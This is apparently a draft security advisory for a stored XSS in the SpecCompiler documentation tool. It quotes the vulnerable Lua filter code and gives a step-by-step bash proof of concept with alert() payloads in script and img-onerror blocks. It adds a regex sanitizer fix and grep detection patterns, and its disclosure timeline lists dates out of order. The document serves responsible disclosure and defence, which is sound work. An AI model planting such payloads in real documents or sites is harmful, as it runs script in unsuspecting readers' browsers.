# Security Advisory — Stored Cross-Site Scripting (XSS) via raw HTML/JS passthrough into the generated web app in SpecCompiler

![CWE-79](https://img.shields.io/badge/CWE--79-555555?style=flat-square) ![STORED_XSS](https://img.shields.io/badge/STORED_XSS-orange?style=flat-square) ![Severity Medium](https://img.shields.io/badge/SEVERITY-Medium-orange?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Medium
> **CVSS:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
> **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler reads documents with the Pandoc `commonmark_x` reader with raw HTML enabled, and the HTML filter passes non-SpecCompiler `RawBlock`/`RawInline` elements through unchanged. As a result, raw HTML/JS authored as a **block** element in a Markdown document survives the filter and is bundled, unescaped, into the generated HTML web application. A document containing a `<script>` block, a `<div>…</div>` block, or an `<iframe>` therefore injects executable content that runs when any reader opens the generated site — a stored XSS. The behaviour was reproduced with the real filter and the full pipeline.

> Note on the payload shape: a **block-level** HTML element (`<script>…</script>`, `<div>…</div>`, `<iframe>`) is preserved as raw HTML. A bare **inline** `<img>`/`<svg>` on its own line is escaped by the Pandoc reader; to inject through an image, wrap it in a block element (e.g. `<div><img src=x onerror=…></div>`).

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same filter/reader/bundling code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `models/default/filters/html.lua` (raw passthrough), `src/core/engine.lua` (reader enables raw HTML), `models/default/postprocessors/html5.lua` (bundling)
- **Access vector:** network — the generated HTML/web app is served to and opened by a victim; the payload is embedded at build time from an untrusted document
- **Unaffected:** not assessed

## 3. Vulnerability description

The document reader is invoked with `pandoc.read(content, "commonmark_x+sourcepos")`, which enables raw HTML parsing. The HTML filter's pass 2 handles `RawBlock` and `RawInline` elements: only blocks/inlines whose format is `speccompiler` are converted, while all other raw elements are returned unchanged. Consequently, raw HTML authored in the untrusted Markdown reaches the generated output. The HTML5 postprocessor then extracts the body of each generated page and concatenates it into `index.html` without sanitization, so injected script runs in the context of the bundled web app.

This is the **root** of the HTML-output XSS group. Because raw HTML blocks pass through by design, an attacker who controls the document body can already inject `<script>` here; the unescaped-field advisories (`06` caption, `07` label/anchor, `11` section id) are additional sinks of the same underlying problem — the generated HTML treats document-derived content as trusted. They should be addressed together, and for a CNA submission are good candidates to **consolidate into a single "stored XSS in generated HTML output" CVE** with these vectors listed, rather than filed as separate near-identical IDs. (`09` javascript:-URI and `10` DOM-XSS in search are related but have distinct sinks/fixes.)

Verified in the lab: disabling the `raw_html` extension does **not** fix this — `pandoc -f commonmark_x-raw_html -t html` still emits the `<script>` block and the `<div><img onerror=…>` block unchanged, while `-f markdown-raw_html` escapes them. An explicit sanitizer at the bundling step is therefore required (see section 11).

### Required conditions

- **Authentication:** none for the victim viewing the generated site.
- **Privilege:** none.
- **Access vector:** network — the generated web app/page is opened by the victim.
- **User interaction:** required — the victim opens the generated HTML page or web app.
- **Configuration:** an HTML output (default) generated from an untrusted document that contains raw HTML/JS as a block element.

## 4. Impact

### Impact on confidentiality

Low. Script can read data accessible to the generated page's origin.

### Impact on integrity

Low. Script can modify the page presented to the victim.

### Impact on availability

None directly.

The scope is changed (`S:C`) because script executes in the victim's browser context.

## 5. Classification

### CVSS

- **CVSS 3.1:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
  - `AV:N` — the generated page is viewed in a browser over the network.
  - `AC:L` — raw HTML in the document is sufficient.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must open the generated page.
  - `S:C` — script executes in the victim's browser context.
  - `C:L/I:L/A:N` — limited confidentiality and integrity impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')

### CAPEC

- CAPEC-592 — Stored XSS

## 6. Exploitation scenario

1. The attacker prepares a Markdown document containing raw HTML/JS as a block element, for example a `<script>alert(1)</script>` block or a `<div><img src=x onerror=alert(1)></div>` block.
2. The document is included in a project that generates an HTML output.
3. The victim builds the project; the raw HTML passes through the filter and is bundled into the generated pages and the web app.
4. The victim (or any reader) opens the generated page.
5. The injected script executes in the reader's browser.

## 7. Technical evidence

### Affected component (file:line)

- `models/default/filters/html.lua:507-521` (`RawBlock`/`RawInline` passthrough) — non-`speccompiler` raw elements returned unchanged.
- `src/core/engine.lua:252` — reader invoked as `commonmark_x+sourcepos`, enabling raw HTML.
- `models/default/postprocessors/html5.lua:353-359` (body extraction) and `:493-532` (bundling) — body content concatenated into `index.html` without sanitization.

### Vulnerable code

`models/default/filters/html.lua:507-521` at commit `5a3129f0`:

```lua
    RawBlock = function(block)
        if block.format == "speccompiler" then
            return convert_speccompiler_block(block)
        end
        -- Pass through other RawBlocks unchanged
        return block
    end,

    RawInline = function(inline)
        if inline.format == "speccompiler" then
            return convert_speccompiler_inline(inline)
        end
        -- Pass through other RawInlines unchanged
        return inline
    end,
```

`src/core/engine.lua:252`:

```lua
        local doc = pandoc.read(content, "commonmark_x+sourcepos")
```

`models/default/postprocessors/html5.lua:353-359`:

```lua
local function extract_body_content(path)
    local file = io.open(path, "r")
    if not file then return nil end
    local content = file:read("*all")
    file:close()
    return content:match("<body[^>]*>(.-)</body>")
end
```

`models/default/postprocessors/html5.lua:493-506`:

```lua
	    for _, path in ipairs(all_paths) do
	        local filename = path:match("([^/]+)$")
	        local spec_id = filename:match("^(.+)%.html$")

        if spec_id then
            local body = extract_body_content(path)
            if body then
                doc_sections[#doc_sections + 1] = content_tpl.render_section(
                    spec_id, body, is_first
                )
                is_first = false
            end
        end
	    end
```

Attacker-controlled Markdown (block-level raw HTML):

```markdown
# Stored XSS via raw HTML passthrough

Texto normal.

<script>alert('Poc-San')</script>

<div><img src=x onerror=alert('Poc-San')></div>
```

### Observed result

The real pipeline produced output in which the raw block elements survived the filter unchanged:

```text
182:<script>alert('Poc-San')</script>
186:<div><img src=x onerror=alert('Poc-San')></div>
index.html (app bundlado) contém o payload: 2
```

Both survive into `build/www/index.html`, so opening the app executes the `<script>` and the `onerror` handler. (A bare inline `<img>` on its own line is instead escaped by the reader, which is why the block wrapper is used.)

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-08-rawhtml-source.png" alt="raw HTML in the Markdown document and in the generated output" width="320"></td>
    <td><img src="images/poc-08-rawhtml-exec.png" alt="raw HTML executing in the generated web app (manual open)" width="320"></td>
    <td><img src="images/poc-08-rawhtml-exec-script.png" alt="raw HTML executing when opened by the packaged poc.sh runner" width="320"></td>
  </tr>
  <tr>
    <td align="center">Raw HTML (block) survives into the generated page (steps 1–3)</td>
    <td align="center">Payload executes in the bundled web app (step 4, manual)</td>
    <td align="center">Same execution via the packaged <code>poc.sh</code> run (step 4, script)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything in an isolated test machine or container.

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.
>
> Use a **block-level** payload. A bare `<img>`/`<svg>` on its own line is escaped by the reader; wrap it in a block (`<div>…</div>`).

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-08-rawhtml-source.png` | Steps 1–3 (raw HTML block in the source and the raw tag in the generated HTML) |
| `images/poc-08-rawhtml-exec.png` | Step 4 (the browser executing the injected script/handler, opened manually) |
| `images/poc-08-rawhtml-exec-script.png` | Step 4 via the packaged `poc.sh` (the runner opens the page and the payload executes) |

A packaged runner (`poc.sh`) performs all of the steps below (use `NO_OPEN=1` to skip opening the browser).

### Step 0 — Tools and environment

```bash
pandoc --version | head -1

export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD
```

**Expected result:** the Pandoc version and the commit:
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 1 — Project with a block-level raw HTML payload

````bash
W="$HOME/xss-rawhtml-poc"; rm -rf "$W"; mkdir -p "$W/proj"; cd "$W/proj"

cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (raw HTML)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML

cat > doc.md <<'MD'
# Stored XSS via raw HTML passthrough

Texto normal.

<script>alert('Poc-San')</script>

<div><img src=x onerror=alert('Poc-San')></div>
MD

cat doc.md
````

**Expected result:** `doc.md` with the `<script>` block and the `<div><img … onerror=…>` block.

> Do not start the document with the raw HTML (keep a title/paragraph first), and use a block, not a bare `<img>`.

### Step 2 — Run the build

```bash
cd "$W/proj"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
INFO  Generated html5: build/www/doc.html
INFO  [HTML-POST] Generated web app: build/www/index.html
```

### Step 3 — Evidence: the raw HTML is in the output

```bash
grep -nE "<script>alert|<div><img" build/www/doc.html
echo "index.html contém payload: $(grep -cE "<script>alert|<div><img" build/www/index.html)"
```

**Expected result:**
```text
182:<script>alert('Poc-San')</script>
186:<div><img src=x onerror=alert('Poc-San')></div>
index.html contém payload: 2
```

> **Screenshot 1 (`images/poc-08-rawhtml-source.png`):** the `doc.md` with the raw HTML block and the raw tags in the generated HTML.

### Step 4 — Execute in the browser

```bash
firefox "$W/proj/build/www/index.html" &
# or: chromium "$W/proj/build/www/index.html" &
# or serve it: cd "$W/proj/build/www" && python3 -m http.server 8000  (then http://localhost:8000/index.html)
```

**Expected result:** opening the page executes the `<script>` (and the `onerror` handler) — the alert(s) fire.

> **Screenshot 2 (`images/poc-08-rawhtml-exec.png`):** the browser showing the alert(s) (opened manually; marker `Poc-San`).
>
> **Screenshot 3 (`images/poc-08-rawhtml-exec-script.png`):** the same execution when the page is opened by the packaged `poc.sh` runner (the script uses the marker `Poc-San-Script`, so the dialog shows `Poc-San-Script`).

### Step 5 — Verify the fix (optional)

The practical fix is to **sanitize the bundled body** before embedding it into `index.html` (disabling `raw_html` alone does not cover CommonMark/GFM HTML blocks — see section 11):

```bash
lua5.4 - <<'LUA'
local function sanitize(body)
  body = body:gsub("<script[^>]*>.-</script%s*>", "")
  body = body:gsub("<iframe[^>]*>.-</iframe%s*>", "")
  body = body:gsub("%son%w+%s*=%s*\"[^\"]*\"", "")
  body = body:gsub("%son%w+%s*=%s*'[^']*'", "")
  body = body:gsub("%son%w+%s*=%s*[^%s>]+", "")
  return body
end
local p = [[<script>alert(1)</script><div><img src=x onerror=alert(2)></div>]]
local s = sanitize(p)
print("in : "..p)
print("out: "..s)
print((s:find("<script") == nil and s:find("onerror") == nil) and "[PASS] corpo sanitizado" or "[FAIL] ainda injetavel")
LUA
```

**Expected result:**
```text
out: <div><img src=x></div>
[PASS] corpo sanitizado
```

### Step 6 — Cleanup

```bash
rm -rf "$HOME/xss-rawhtml-poc"
```

**Expected result:** no output.

### Notes and limitations

- The payload must be a **block-level** HTML element; a bare inline `<img>`/`<svg>` is escaped by the reader.
- Execution is observed in a browser; the terminal only shows the raw tag in the HTML.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with `project.yaml` (default template, HTML output) and a document containing raw HTML/JS as a block.
2. Run the build (or `poc.sh`).
3. Inspect the generated HTML for the raw element.
4. Open the generated page/web app and observe execution.

## 10. Mitigation

- Sanitize the bundled document body with an allow-list before embedding it into `index.html` (this is the reliable fix; see the note in section 11).
- Strip or neutralize `<script>`, `<iframe>`, event-handler attributes, and `javascript:`/`data:` URLs in generated output.
- If raw HTML is not required, disable it at the reader where the reader honours the extension, and prefer a reader/configuration where HTML blocks are escaped.
- Consider rendering untrusted content in a sandboxed iframe with a strict Content Security Policy.

## 11. Fix

Recommended change: sanitize the body content before bundling (allow-list / strip script and handlers).

```lua
-- html5.lua: sanitize body content before bundling
local function sanitize_body(body)
    body = body:gsub("<script[^>]*>.-</script%s*>", "")
    body = body:gsub("<iframe[^>]*>.-</iframe%s*>", "")
    body = body:gsub("%son%w+%s*=%s*\"[^\"]*\"", "")
    body = body:gsub("%son%w+%s*=%s*'[^']*'", "")
    body = body:gsub("%son%w+%s*=%s*[^%s>]+", "")
    return body
end
```

> Implementation note: disabling the `raw_html` extension does **not** neutralize raw HTML **blocks** with the `commonmark`/`commonmark_x`/`gfm` readers (they still emit HTML blocks). Verified in the lab: `pandoc -f commonmark_x-raw_html -t html` still emits `<script>alert(1)</script>`, while `-f markdown-raw_html` escapes it. Therefore an explicit sanitizer (as above) is required for the bundling step, regardless of the reader.

### Implemented change

[to be completed]

## 12. Detection and indicators

- Raw HTML tags or `<script>` blocks in source Markdown destined for HTML output.
- Generated HTML or `index.html` containing `<script>` or event-handler attributes that were not authored by the template.
- `<script`, `<iframe`, `onerror=`, `onload=`, `javascript:` URLs, or other injection signatures in the bundled body.

### Example log search

```bash
# Flag raw HTML/JS blocks in source documents
grep -rnE '<(script|iframe|div[^>]*>.*onerror|<svg)' --include=*.md . 2>/dev/null
# Flag injected script or handlers in the generated web app
grep -rnE '<script|onerror=|onload=' build/www/index.html 2>/dev/null
```

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Channel used:** [to be completed]
- **Date of first notification:** [DD/MM/YYYY]
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html
- CAPEC-592 — Stored XSS: https://capec.mitre.org/data/definitions/592.html
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com
